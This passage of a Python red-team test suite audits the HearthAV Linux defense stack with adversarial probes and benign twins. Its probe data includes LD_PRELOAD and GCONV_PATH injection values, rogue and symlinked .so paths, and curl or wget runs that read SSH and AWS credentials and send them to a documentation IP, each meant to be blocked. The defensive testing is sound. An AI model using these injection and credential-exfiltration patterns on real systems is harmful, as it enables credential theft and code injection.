#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Suite — Law 5 Round 4 Final Generalization Audit (Law5-R4).

Audits commit `41b1a07` (`research/quiet-shield-v1`) across Workstreams 1A-1E using
18 brand-new, unseen generalization probes (13 adversarial + 5 unseen benign twins,
100% benign synthetic fixtures per Law 7) across four live execution modalities:
  1. Host Python (`installer.account` boundary UID matrix, repo-wide `<60000` UID sweep,
     `RC-11` honey-canary entropy, `RC-03` `STATE_SECRET_COMPONENT=0x103`, `RC-10` 3-manifest parity)
  2. Host C11 harnesses compiled directly against live BPF/LSM sources (`sensor.bpf.c`, `self.bpf.c`)
  3. Air-gapped Linux 6.8 KVM guest execution via `vm_runner.py` (all 4 desktop `.so`
     `ctypes.CDLL` `/proc/self/maps` capture + space-suffixed rogue `.so` `/proc/self/maps` capture,
     full `RC-19`/`RC-13` cross-process & restart-duplicate lifecycle, `RC-04`/`RC-05` regressions,
     `RC-22`/`RC-14` `AF_UNIX SOCK_SEQPACKET` wire capture + EOF/rejected/malformed/ECONNRESET/timeout,
     `RC-21`/`RC-18` CLI `--no-sysctl` & custom sysctl preservation, `RC-10` parent-child `ptrace`)
  4. Ephemeral offline Docker (`hearthav-lab:phase3`, `/repo:ro`, `--network none`, non-root `-u uid:gid`)
     compiled Rust tests against live `hearthd::defenses`, `hearthd::wall::Wall::apply_mesh_cue`,
     `hearth_ipc::Listener::request_verified` ↔ live Python `hearth_mesh.send_wall_cue_ipc()`,
     `hearth-wall`, and `hearth-abi`

Strictly READ-ONLY on `HearthAV/` and `install-hearthav.sh`. Programmatically asserts
`0` SHA-256 overlap with ALL 318 prior items (`240` in `qs_master_corpus.json` + `32`
in `rt_law4_report.json` + `26` in `rt_law5_report.json` + `20` in `rt_law5_r3_report.json`)
and `0` internal duplicates.
"""

from __future__ import annotations

import argparse
import ast
import ctypes
import hashlib
import hmac as _hmac
import importlib.util
import inspect
import json
import os
from pathlib import Path
import re
import shutil
import socket
import sqlite3
import subprocess
import sys

sys.dont_write_bytecode = True

import tempfile
import threading
import time
from types import SimpleNamespace
from typing import Any
import uuid

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTH_ROOT = REPO_ROOT / "HearthAV"
MASTER_CORPUS_PATH = REPO_ROOT / "research/quiet_shield_v1/corpus/qs_master_corpus.json"
LAW4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law4_report.json"
LAW5_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_report.json"
LAW5_R3_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r3_report.json"
DEFAULT_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r4_report.json"
AUDITED_COMMIT = "41b1a07"

SRC_DIRS = [
    HEARTH_ROOT / "src/audit_policy",
    HEARTH_ROOT / "src/monitoring",
    HEARTH_ROOT / "src/immune",
    HEARTH_ROOT / "src/hearthshell",
    HEARTH_ROOT / "src/setup",
    HEARTH_ROOT / "src/scanning",
    HEARTH_ROOT / "src/desktop_ui",
    HEARTH_ROOT / "src/offline_rescue",
    HEARTH_ROOT / "src/unified_core",
    HEARTH_ROOT / "packaging",
]


def _add_hearth_paths() -> None:
    for d in SRC_DIRS:
        s = str(d)
        if d.is_dir() and s not in sys.path:
            sys.path.insert(0, s)


def _fnv1a64(data: bytes) -> int:
    h = 0xCBF29CE484222325
    for b in data:
        h ^= b
        h = (h * 0x0100000001B3) & 0xFFFFFFFFFFFFFFFF
    return 1 if h == 0 else h


def watch_ioc_key_v4(octets: tuple[int, int, int, int], port: int) -> int:
    """Exact mirror of `hearth_wall::watch_ioc_key` for IPv4 `(ip, port)`."""
    buf = bytes([4, *octets]) + int(port).to_bytes(2, "little")
    return _fnv1a64(buf)


# ---------------------------------------------------------------------------
# 18 Brand-New Law 5 R4 Generalization Probe Definitions + SHA-256 Proof (vs 318)
# ---------------------------------------------------------------------------
def _probe_def(
    pid: str,
    workstream: str,
    probe_type: str,
    category: str,
    kind: str,
    title: str,
    execution_env: str,
    payload: dict[str, Any],
    expected: dict[str, Any],
) -> dict[str, Any]:
    canonical = json.dumps(
        {"category": category, "kind": kind, "payload": payload, "expected": expected},
        sort_keys=True,
        separators=(",", ":"),
    )
    payload_only = json.dumps(payload, sort_keys=True, separators=(",", ":"))
    return {
        "id": pid,
        "workstream": workstream,
        "probe_type": probe_type,
        "category": category,
        "kind": kind,
        "title": title,
        "execution_env": execution_env,
        "payload": payload,
        "expected": expected,
        "sha256": hashlib.sha256(canonical.encode("utf-8")).hexdigest(),
        "payload_sha256": hashlib.sha256(payload_only.encode("utf-8")).hexdigest(),
    }


def build_probe_catalog() -> list[dict[str, Any]]:
    return [
        # --- Workstream 1A (4 probes: 1 benign twin, 3 adversarial) ---
        _probe_def(
            "L5R4-1A-01", "1A", "benign_twin", "L5R4_OZCR",
            "defenses_desktop_4_native_libs_real_kvm_maps_and_fs_accepted",
            "Law 5 R4 1A Unseen Benign Twin (RC-20): Real KVM ctypes.CDLL of all 4 regular UID-owned 0o644 HearthAV libs (libhi_core.so, libhs_lex_core.so, libhs_confinement.so, libhs_atlas.so) in verified ~/.local/share/hearthav-desktop/ accepted by compiled maps_has_untrusted_exec_for(&maps, Some((desktop_dir, uid, true)))",
            "kvm+docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-20",
                "twin": "all_4_desktop_native_libs_0644_real_fs",
                "libs": ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"],
                "mode": "0o644",
            },
            {
                "kvm_loaded_all_4_libs": True,
                "all_4_accepted_with_check_fs_true": True,
            },
        ),
        _probe_def(
            "L5R4-1A-02", "1A", "adversarial", "L5R4_OZCR",
            "defenses_desktop_7_adversarial_lib_vectors_rejected",
            "Law 5 R4 1A (RC-20): Compiled maps_has_untrusted_exec_for rejects all 7 adversarial vectors (0o666 libhi_core.so, 0o664 libhi_core.so, symlink libhi_core.so->/tmp/evil.so, evil.so in desktop dir, sub/libhi_core.so nested subdir, libhi_core.so (deleted), and native/system mode desktop_dir=None mapping desktop libhi_core.so)",
            "docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-20",
                "vectors": [
                    "mode_0666_libhi_core",
                    "mode_0664_libhi_core",
                    "symlink_to_tmp_evil",
                    "evil_so_in_desktop_dir",
                    "nested_sub_libhi_core",
                    "deleted_libhi_core",
                    "native_mode_none_desktop_libhi_core",
                ],
            },
            {
                "all_7_rejected": True,
            },
        ),
        _probe_def(
            "L5R4-1A-03", "1A", "adversarial", "L5R4_OZCR",
            "defenses_maps_whitespace_truncated_rogue_desktop_so_bypass",
            "Law 5 R4 1A Unseen Generalization Attack (RC-20): Real KVM ctypes.CDLL loading 0o666 world-writable 'libhi_core.so evil.so' and nested 'libhi_core.so /evil.so' alongside valid 0o644 libhi_core.so must be rejected by maps_has_untrusted_exec_for(&maps, Some((desktop_dir, uid, true)))",
            "kvm+docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-20",
                "vector": "proc_maps_split_whitespace_path_truncation",
                "rogue_paths": [
                    "~/.local/share/hearthav-desktop/libhi_core.so evil.so",
                    "~/.local/share/hearthav-desktop/libhi_core.so /evil.so",
                ],
                "rogue_mode": "0o666",
            },
            {
                "space_suffixed_rogue_rejected": True,
                "space_nested_rogue_rejected": True,
            },
        ),
        _probe_def(
            "L5R4-1A-04", "1A", "adversarial", "L5R4_OZCR",
            "defenses_rc12_and_1a_spot_regressions",
            "Law 5 R4 1A Regressions (RC-12/RC-01/RC-02/RC-03/RC-11): >64KiB environ fail-closed, GCONV_PATH/GLIBC_TUNABLES/LD_PRELOAD rejected, TracerPid!=0 rejected, intermediate symlinked .local/share/hearthav-desktop/.desktop-install rejected, plus RC-01/02/03/11 zero regressions",
            "host_py+docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-12/RC-01/RC-02/RC-03/RC-11",
                "environ_bytes": 65540,
                "env_vars": ["GCONV_PATH=/tmp/r4_gc", "GLIBC_TUNABLES=glibc.malloc.check=2", "LD_PRELOAD=/tmp/r4_ld.so"],
                "tracer_pid": 4321,
                "symlinks": ["home", ".local", "share", "hearthav-desktop", ".desktop-install"],
            },
            {
                "rc12_all_ok": True,
                "rc01_02_03_11_all_ok": True,
            },
        ),

        # --- Workstream 1B (4 probes: 3 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R4-1B-01", "1B", "adversarial", "L5R4_KSIR",
            "immune_rc19_rc13_cross_process_sync_replay_and_tamper_matrix",
            "Law 5 R4 1B (RC-19/RC-13): Live KVM full cross-process lifecycle — eng1 thaws inc-r4-1 (mark_false_positive=False) -> eng2.sync_external_control() succeeds ONCE (synced=1, 0 exceptions, ML unfrozen) -> eng2 duplicate rejected -> post-restart eng3 duplicate rejected -> tampered fp/lineage/wrong boot_id/unauth find_incident_containment all rejected",
            "kvm",
            {
                "round": "Law5-R4",
                "target_rc": "RC-19/RC-13",
                "incident_id": "inc-r4-1",
                "lineage_id": "lin-r4-alpha",
                "tamper_lineage_id": "lin-r4-spoof",
                "wrong_boot_id": "11111111-2222-4333-8444-555555555555",
            },
            {
                "eng2_first_sync_once_ok": True,
                "eng2_dup_rejected": True,
                "eng3_restart_dup_rejected": True,
                "tamper_fp_lineage_bootid_rejected": True,
                "unauth_containment_preserved": True,
            },
        ),
        _probe_def(
            "L5R4-1B-02", "1B", "adversarial", "L5R4_KSIR",
            "immune_rc19_inproc_restart_duplicate_earlier_seq_nonce_attack",
            "Law 5 R4 1B Unseen Attack (RC-19): Live KVM in-process restart-duplicate — eng1 thaws inc-r4-2 at seq=k (never synced by another process so consumed_thaw_nonces has no entry), attacker copies seq=k row to seq=k+1 (same thaw_nonce & valid auth_mac), fresh post-restart eng_restart sets _last_thaw_seq=k and runs sync_external_control() -> MUST reject seq=k+1 via earlier seq < ev_seq check",
            "kvm",
            {
                "round": "Law5-R4",
                "target_rc": "RC-19",
                "incident_id": "inc-r4-2",
                "lineage_id": "lin-r4-beta",
                "attack": "copy_unsynced_seq_k_to_seq_k_plus_1_after_restart",
            },
            {
                "sqlite_consumed_table_empty_for_nonce": True,
                "restart_eng_rejects_seq_k_plus_1": True,
                "ml_remains_frozen": True,
            },
        ),
        _probe_def(
            "L5R4-1B-03", "1B", "adversarial", "L5R4_KSIR",
            "immune_rc04_rc05_spot_regressions_kvm",
            "Law 5 R4 1B Regressions (RC-04/RC-05): Live KVM over-TTL (3605s) & expired (-10s) tokens rejected, undo_incident(require_auth=True) auth + 0-strike invariant, non-cgroup python3 -I peer rejected, and _replace_file_safe under 0555 RO parent rejects symlink/hardlink/foreign-UID/TOCTOU",
            "kvm",
            {
                "round": "Law5-R4",
                "target_rc": "RC-04/RC-05",
                "bad_ttls_s": [3605, -10],
                "ro_mode": "0o555",
            },
            {
                "rc04_ok": True,
                "rc05_ok": True,
            },
        ),
        _probe_def(
            "L5R4-1B-04", "1B", "benign_twin", "L5R4_KSIR",
            "immune_benign_cross_proc_thaw_sync_undo_and_ro_profile_heal",
            "Law 5 R4 1B Unseen Benign Twin (RC-19/RC-05): Live KVM legitimate eng1 thaw + cross-process eng2 sync (unfrozen + callback), authenticated undo restoring autostart file, and 0555 RO-parent .profile clean healing",
            "kvm",
            {
                "round": "Law5-R4",
                "twin": "cross_proc_thaw_sync_undo_ro_profile",
                "incident_id": "inc-r4-twin-1b",
                "rc_target": ".profile",
            },
            {
                "cross_proc_sync_ok": True,
                "auth_undo_ok": True,
                "ro_profile_healed": True,
            },
        ),

        # --- Workstream 1C (4 probes: 3 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R4-1C-01", "1C", "adversarial", "L5R4_MWER",
            "mesh_wall_cue_ipc_eof_rejected_malformed_ok_and_4_frame_rust_parity",
            "Law 5 R4 1C (RC-22/RC-14/RC-06): Live KVM AF_UNIX SOCK_SEQPACKET test — send_wall_cue_ipc() returns False on post-recv EOF b'', b'rejected', malformed b'err', and True ONLY on b'ok'; exact 4 wire frames (including string '203.0.113.99:9443' and numeric target_peer) parsed & enforced 4/4 by compiled Rust Wall::apply_mesh_cue()",
            "kvm+docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-22/RC-14/RC-06",
                "scrutiny_pid": 6250,
                "scrutiny_lineage": 0xBEEF01,
                "hold_pid": 6251,
                "hold_lineage": 0xBEEF02,
                "numeric_ioc_ip": "198.51.100.77",
                "numeric_ioc_port": 8443,
                "string_ioc": "203.0.113.99:9443",
                "reply_cases": ["ok", "eof_empty", "rejected", "malformed_err"],
            },
            {
                "eof_false": True,
                "rejected_false": True,
                "malformed_err_false": True,
                "ok_true": True,
                "rust_4_of_4_enforced": True,
            },
        ),
        _probe_def(
            "L5R4-1C-02", "1C", "adversarial", "L5R4_MWER",
            "mesh_wall_cue_ipc_real_hearthd_request_verified_econnreset_and_timeout",
            "Law 5 R4 1C Unseen Generalization Attack (RC-22): Live KVM server + ACTUAL compiled Rust hearth_ipc::Listener::request_verified(|| Some(uid), defenses::is_verified_alerts_peer) dropping unverified peer fd WITHOUT calling recv() (triggering ECONNRESET on client.recv(64)), plus stalled no-reply timeout -> send_wall_cue_ipc() MUST return False",
            "kvm+docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-22",
                "vector": "hearthd_request_verified_close_without_recv_econnreset_and_timeout",
                "live_rust_server": "hearth_ipc::Listener::request_verified + defenses::is_verified_alerts_peer",
            },
            {
                "kvm_close_without_recv_returns_false": True,
                "rust_real_request_verified_reject_returns_false": True,
                "stalled_no_reply_timeout_returns_false": True,
            },
        ),
        _probe_def(
            "L5R4-1C-03", "1C", "adversarial", "L5R4_MWER",
            "wall_rc15_curl_wget_cred_exfil_regression",
            "Law 5 R4 1C Regression (RC-15/RC-06): Compiled Rust hearth-wall Autonomous — verified /usr/bin/curl & /usr/bin/wget reading ~/.ssh/id_ed25519 or ~/.aws/credentials + 2 MiB & 8 MiB HTTPS:443 exfil hit Some(Sever) (4/4), and upstream backup exclusion test passes",
            "docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-15/RC-06",
                "cases": [
                    {"bin": "/usr/bin/curl", "cred": "~/.ssh/id_ed25519", "mib": 2.0},
                    {"bin": "/usr/bin/curl", "cred": "~/.aws/credentials", "mib": 8.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.ssh/id_ed25519", "mib": 2.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.aws/credentials", "mib": 8.0},
                ],
                "dst_ip": "198.51.100.91",
                "dst_port": 443,
            },
            {
                "all_4_sever": True,
                "upstream_backup_test_passes": True,
            },
        ),
        _probe_def(
            "L5R4-1C-04", "1C", "benign_twin", "L5R4_MWER",
            "wall_rc15_benign_curl_wget_3m_non_cred_and_rsync_backup_zero_fp",
            "Law 5 R4 1C Unseen Benign Twin (RC-15): Compiled Rust hearth-wall Autonomous — verified /usr/bin/curl & /usr/bin/wget uploading 3 MiB non-credential Class::Other data over HTTPS:443 -> None, plus rsync cred backup -> None (0 FP)",
            "docker_rust",
            {
                "round": "Law5-R4",
                "twin": "benign_curl_wget_3m_other_and_rsync_cred",
                "binaries": ["/usr/bin/curl", "/usr/bin/wget", "/usr/bin/rsync"],
                "upload_bytes": 3145728,
            },
            {
                "curl_none": True,
                "wget_none": True,
                "rsync_none": True,
            },
        ),

        # --- Workstream 1D (3 probes: 2 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R4-1D-01", "1D", "adversarial", "L5R4_TKCR",
            "uid_boundary_60000_65533_full_stack_regression",
            "Law 5 R4 1D Regression (RC-16/RC-07): installer.account() accepts 6/6 [60000..65533] & rejects 4/4 [0,999,65534,65535]; Rust ABI->Wall->Responses accepts 6/6 & rejects 4/4; 0 residual <60000 desktop UID checks",
            "host_py+docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-16/RC-07",
                "accept_uids": [60000, 60001, 60513, 61184, 65519, 65533],
                "reject_uids": [0, 999, 65534, 65535],
            },
            {
                "installer_6_and_4": True,
                "rust_6_and_4": True,
                "zero_residual_lt_60000": True,
            },
        ),
        _probe_def(
            "L5R4-1D-02", "1D", "adversarial", "L5R4_TKCR",
            "uid_storm_attackers_sensor_self_bpf_and_covert_af_regressions",
            "Law 5 R4 1D Regressions (RC-17/RC-08/RC-09): Under 10-eq & 80-rot UidStorm(1000), self.loss==false and /tmp/r4_storm_exfil + python3 + cred-curl hit Some(Sever); live C11 sensor.bpf.c & self.bpf.c + Rust covert AF_PACKET/AF_VSOCK/AF_XDP proto==0 hold",
            "host_c11+docker_rust",
            {
                "round": "Law5-R4",
                "target_rc": "RC-17/RC-08/RC-09",
                "storms": [10, 80],
                "attackers": ["/tmp/r4_storm_exfil", "/usr/bin/python3", "/usr/bin/curl+cred"],
                "dst_ip": "198.51.100.204",
            },
            {
                "storm_attackers_sever_loss_false": True,
                "sensor_and_self_c11_ok": True,
                "covert_af_3_of_3": True,
            },
        ),
        _probe_def(
            "L5R4-1D-03", "1D", "benign_twin", "L5R4_TKCR",
            "uid_storm_6_benign_twins_zero_collateral_regression",
            "Law 5 R4 1D Unseen Benign Twin (RC-17): Under 10-eq & 80-rot UidStorm(1000), rsync, borg, thunderbird, git, firefox, and ssh ALL get None (0/12 collateral severs)",
            "docker_rust",
            {
                "round": "Law5-R4",
                "twin": "six_benign_apps_under_r4_uid_storm",
                "apps": ["/usr/bin/rsync", "/usr/bin/borg", "/usr/bin/thunderbird", "/usr/bin/git", "/usr/lib/firefox/firefox", "/usr/bin/ssh"],
                "storms": [10, 80],
            },
            {
                "collateral_severs": 0,
            },
        ),

        # --- Workstream 1E (3 probes: 2 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R4-1E-01", "1E", "adversarial", "L5R4_QSDP",
            "setup_desktop_cli_no_sysctl_parse_help_plan_and_admin_core",
            "Law 5 R4 1E (RC-21): Live KVM CLI — setup_desktop.py --quiet-shield --no-sysctl --check parses cleanly (rc!=2, zero unrecognized arg error); --help documents --no-sysctl; apply_quiet_shield_args sets quiet_shield_sysctl=False with --no-sysctl & True without; admin_core emits --quiet-shield-sysctl iff True",
            "kvm",
            {
                "round": "Law5-R4",
                "target_rc": "RC-21",
                "cli_args": ["--quiet-shield", "--no-sysctl", "--check"],
                "help_flag": "--no-sysctl",
            },
            {
                "cli_parses_cleanly": True,
                "help_documents_no_sysctl": True,
                "plan_sets_false_and_true": True,
                "admin_core_flag_matches": True,
            },
        ),
        _probe_def(
            "L5R4-1E-02", "1E", "adversarial", "L5R4_QSDP",
            "setup_core_and_shell_custom_sysctl_preservation_regression",
            "Law 5 R4 1E Regression (RC-18): Live KVM — custom non-managed sysctl drop-in preserved across setup_core.install/remove_quiet_shield_sysctl() AND install-hearthav.sh --no-sysctl guard; managed & legacy Phase-1 drop-ins updated/removed cleanly; symlink & hardlink rejected",
            "kvm",
            {
                "round": "Law5-R4",
                "target_rc": "RC-18",
                "custom_header": "# Site admin sysctl policy R4 — preserve verbatim",
            },
            {
                "custom_preserved_install_and_remove": True,
                "managed_and_legacy_handled": True,
                "symlink_and_hardlink_rejected": True,
                "shell_guard_ok": True,
            },
        ),
        _probe_def(
            "L5R4-1E-03", "1E", "benign_twin", "L5R4_QSDP",
            "quiet_shield_kvm_ptrace_balanced_upgrade_and_3_manifest_parity",
            "Law 5 R4 1E Unseen Benign Twin (RC-10/RC-21): Live KVM unprivileged parent-child ptrace(PTRACE_ATTACH) rc=0 under yama.ptrace_scope=1, fresh --quiet-shield Balanced vs upgrade opt-out preservation, and canonical sysctl matching across .deb, portable, and build-setup.py",
            "host_py+kvm",
            {
                "round": "Law5-R4",
                "twin": "r4_ptrace_balanced_optouts_3_manifests",
                "expected_ptrace_rc": 0,
            },
            {
                "ptrace_rc_0": True,
                "fresh_and_upgrade_ok": True,
                "all_3_manifests_match": True,
            },
        ),
    ]


def verify_zero_sha256_overlap_318(probes: list[dict[str, Any]]) -> tuple[int, int]:
    """Fail loudly if ANY Law 5 R4 probe overlaps ALL 318 prior items (240+32+26+20) or duplicates internally."""
    master_data = json.loads(MASTER_CORPUS_PATH.read_text(encoding="utf-8"))
    master_items = master_data["items"] if isinstance(master_data, dict) else master_data
    law4_items = json.loads(LAW4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_items = json.loads(LAW5_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r3_items = json.loads(LAW5_R3_REPORT_PATH.read_text(encoding="utf-8"))["probes"]

    all_prior = list(master_items) + list(law4_items) + list(law5_items) + list(law5_r3_items)
    prior_total = len(all_prior)
    if prior_total != 318:
        raise RuntimeError(f"Expected 318 prior items (240 + 32 + 26 + 20), got {prior_total}")

    prior_hashes: set[str] = set()
    for it in all_prior:
        if "sha256" in it:
            prior_hashes.add(str(it["sha256"]).lower())
        if "payload_sha256" in it:
            prior_hashes.add(str(it["payload_sha256"]).lower())
        p_raw = json.dumps(it.get("payload", {}), sort_keys=True, separators=(",", ":"))
        prior_hashes.add(hashlib.sha256(p_raw.encode("utf-8")).hexdigest().lower())

    seen_full: set[str] = set()
    seen_payload: set[str] = set()
    overlap = 0
    for p in probes:
        h1 = p["sha256"].lower()
        h2 = p["payload_sha256"].lower()
        if h1 in prior_hashes or h2 in prior_hashes:
            overlap += 1
        if h1 in seen_full or h2 in seen_payload:
            raise RuntimeError(f"Internal duplicate Law 5 R4 probe hash for {p['id']}")
        seen_full.add(h1)
        seen_payload.add(h2)
    if overlap > 0:
        raise RuntimeError(f"FATAL: {overlap} SHA-256 overlap(s) with prior 318 items!")
    return overlap, prior_total


# ---------------------------------------------------------------------------
# Modality 1: Host Python Probes (RC-16 UID Matrix, RC-11, RC-03, RC-10)
# ---------------------------------------------------------------------------
def run_host_python_probes() -> dict[str, Any]:
    _add_hearth_paths()
    shared: dict[str, Any] = {}

    import guard
    import installer

    accept_uids = [60000, 60001, 60513, 61184, 65519, 65533]
    reject_uids = [0, 999, 65534, 65535]

    def _inst_ok(u: int) -> bool:
        try:
            installer.account(SimpleNamespace(pw_name="homedr4", pw_uid=u, pw_dir="/home/homedr4"))
            return True
        except ValueError:
            return False

    inst_acc = [_inst_ok(u) for u in accept_uids]
    inst_rej = [not _inst_ok(u) for u in reject_uids]
    guard_acc = [bool(guard.CORE_UID.fullmatch(str(u))) for u in accept_uids]
    guard_rej = [not bool(guard.CORE_UID.fullmatch(str(u))) for u in reject_uids]

    uid_lt_60k_re = re.compile(
        r"(?:pw_uid|uid|UID)\s*(?:<\s*60000|<=\s*59999|in\s*range\(\s*1000\s*,\s*60000\s*\)|1000\s*-\s*59999|1000\.\.=59999)"
    )
    residual_hits: list[str] = []
    code_exts = {".py", ".rs", ".c", ".h", ".sh"}
    for sub in ("src", "packaging", "confinement", "core"):
        root = HEARTH_ROOT / sub
        for fp in root.rglob("*"):
            if not fp.is_file() or fp.suffix not in code_exts:
                continue
            rel = str(fp.relative_to(REPO_ROOT))
            if "/tests/" in rel or fp.name.startswith("test_") or fp.name == "tests.rs":
                continue
            txt = fp.read_text(encoding="utf-8", errors="ignore")
            for lineno, line in enumerate(txt.splitlines(), 1):
                if uid_lt_60k_re.search(line):
                    residual_hits.append(f"{rel}:{lineno}:{line.strip()}")

    install_sh_lines = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8").splitlines()
    shell_496_ok = any("UID 1000-65533" in ln for ln in install_sh_lines[485:505]) and not any(
        "UID 1000-59999" in ln for ln in install_sh_lines
    )

    shared["rc16"] = {
        "inst_acc": inst_acc,
        "inst_rej": inst_rej,
        "guard_acc": guard_acc,
        "guard_rej": guard_rej,
        "residual_hits": residual_hits,
        "shell_496_ok": shell_496_ok,
    }

    # RC-11 regression: 5 consecutive create_honey_canaries() runs
    import hearthshell_detonate as hd

    hosts: list[str] = []
    guids: list[str] = []
    times_used: list[int] = []
    v4_re = re.compile(r"^\{[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}\}$")
    valid_v4 = True
    for _ in range(5):
        spec = hd.create_honey_canaries()
        files = spec.guest_files()
        ff_raw = next(v for k, v in files.items() if k.endswith("/logins.json"))
        login = json.loads(ff_raw)["logins"][0]
        hosts.append(str(login["hostname"]))
        g = str(login["guid"])
        guids.append(g)
        times_used.append(int(login["timesUsed"]))
        if not v4_re.fullmatch(g):
            valid_v4 = False
        else:
            u = uuid.UUID(g.strip("{}"))
            if u.version != 4 or u.variant != uuid.RFC_4122:
                valid_v4 = False
    shared["rc11_ok"] = (
        len(set(hosts)) == 5
        and len(set(guids)) == 5
        and valid_v4
        and len(set(times_used)) >= 2
        and all(h != "https://git.internal.local" for h in hosts)
    )

    # RC-03 regression: STATE_SECRET_COMPONENT=0x103 across labels.rs & both gate.bpf.c
    labels_txt = (HEARTH_ROOT / "core/crates/hearth-bpf/src/labels.rs").read_text(encoding="utf-8")
    gate_core_txt = (HEARTH_ROOT / "core/bpf/gate.bpf.c").read_text(encoding="utf-8")
    gate_lsm_txt = (HEARTH_ROOT / "confinement/lsm/gate.bpf.c").read_text(encoding="utf-8")
    shared["rc03_ok"] = (
        "0x103" in labels_txt
        and "STATE_SECRET_COMPONENT" in gate_core_txt
        and "STATE_SECRET_COMPONENT" in gate_lsm_txt
    )

    # RC-10 shipping parity across .deb, portable, and build-setup.py
    import portable
    import setup_core as sc

    qs_bytes = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_bytes()
    spec_bs = importlib.util.spec_from_file_location("build_setup_r4", HEARTH_ROOT / "packaging/build-setup.py")
    assert spec_bs and spec_bs.loader
    build_setup = importlib.util.module_from_spec(spec_bs)
    spec_bs.loader.exec_module(build_setup)
    shared["rc10_manifests_ok"] = (
        any("90-hearthav-quiet-shield.conf" in str(k) for k in guard.SOURCES)
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in portable.sources())
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in build_setup.desktop_sources())
        and sc.quiet_shield_sysctl_bytes() == qs_bytes
    )

    return shared


# ---------------------------------------------------------------------------
# Modality 2: Host C11 Harnesses (Real 3-arg sensor.bpf.c & self.bpf.c)
# ---------------------------------------------------------------------------
def _extract_c_block(path: Path, start_marker: str, end_marker: str) -> str:
    text = path.read_text(encoding="utf-8")
    s = text.index(start_marker)
    e = text.index(end_marker, s)
    return text[s:e]


def run_host_c11_probes() -> dict[str, Any]:
    shared: dict[str, Any] = {}
    with tempfile.TemporaryDirectory(prefix="l5r4_c11_") as td:
        td_path = Path(td)

        sensor_path = HEARTH_ROOT / "core/bpf/sensor.bpf.c"
        sensor_sat_block = _extract_c_block(
            sensor_path, "static __noinline void emit_saturation", "// The process cache is advisory."
        )
        sensor_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <linux/types.h>
#undef __always_inline
#define __always_inline inline __attribute__((always_inline))
#define __noinline __attribute__((noinline))
#define BPF_ANY 0
#define HEARTH_USER_UID_MIN 1000U
#define HEARTH_USER_UID_MAX_EXCL 65534U
#define RATE_FILE 1
#define RATE_SENSITIVE_FILE 4
#define LOSS 14
#define TELEMETRY_SATURATION 2
struct process_key {{ __u64 start; __u32 pid; __u32 pad; }};
struct proc_lineage {{ __u64 root; __u32 uid; }};
struct rate_bucket {{ __u64 win_ts; __u32 count; __u32 suppressed; __u32 notified; __u32 pad; }};
struct rate_key {{ __u64 start; __u32 pid; __u32 bucket; }};
struct uid_rate_key {{ __u32 uid; __u32 bucket; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; struct task_struct *real_parent; __u32 tgid; }};
struct frame {{ __u64 ts, start, pstart, cgroup, ino, dev; __u32 pid, ppid, uid, kind, reason; }};
static __u32 g_uid = 1000;
static __u64 g_now = 10000000000ULL;
static __u64 g_cur_ino = 0;
static struct leader_s g_leader;
static struct task_struct g_task = {{ .group_leader = &g_leader, .real_parent = &g_task, .tgid = 100 }};
static struct frame g_last_sat;
static int g_sat_count = 0;
static int rb_priority, telemetry_rate, uid_telemetry_rate, proc_lineage_map;
static struct {{ struct rate_key k; struct rate_bucket v; int used; }} tmap[256];
static struct {{ struct uid_rate_key k; struct rate_bucket v; int used; }} umap[32];
static __u64 bpf_get_current_uid_gid(void) {{ return g_uid; }}
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_ns(void) {{ return g_now; }}
static void process(struct frame *e, __u32 kind, struct task_struct *t, struct task_struct *p) {{
    (void)p; e->kind = kind; e->pid = t->tgid; e->start = t->group_leader->start_boottime; e->ino = g_cur_ino; e->dev = 7;
}}
static long bpf_ringbuf_output(void *rb, const void *data, __u64 size, __u64 flags) {{
    (void)rb; (void)flags;
    if (size == sizeof(struct frame)) {{ memcpy(&g_last_sat, data, sizeof(struct frame)); g_sat_count++; }}
    return 0;
}}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &proc_lineage_map) return NULL;
    if (map == &telemetry_rate) {{
        const struct rate_key *rk = key;
        for (int i = 0; i < 256; i++)
            if (tmap[i].used && tmap[i].k.pid == rk->pid && tmap[i].k.bucket == rk->bucket && tmap[i].k.start == rk->start)
                return &tmap[i].v;
        return NULL;
    }}
    const struct uid_rate_key *uk = key;
    for (int i = 0; i < 32; i++)
        if (umap[i].used && umap[i].k.uid == uk->uid && umap[i].k.bucket == uk->bucket) return &umap[i].v;
    return NULL;
}}
static int bpf_map_update_elem(void *map, const void *key, const void *val, __u64 flags) {{
    (void)flags;
    if (map == &telemetry_rate) {{
        for (int i = 0; i < 256; i++) if (!tmap[i].used) {{
            tmap[i].used = 1; tmap[i].k = *(const struct rate_key *)key; tmap[i].v = *(const struct rate_bucket *)val; return 0;
        }}
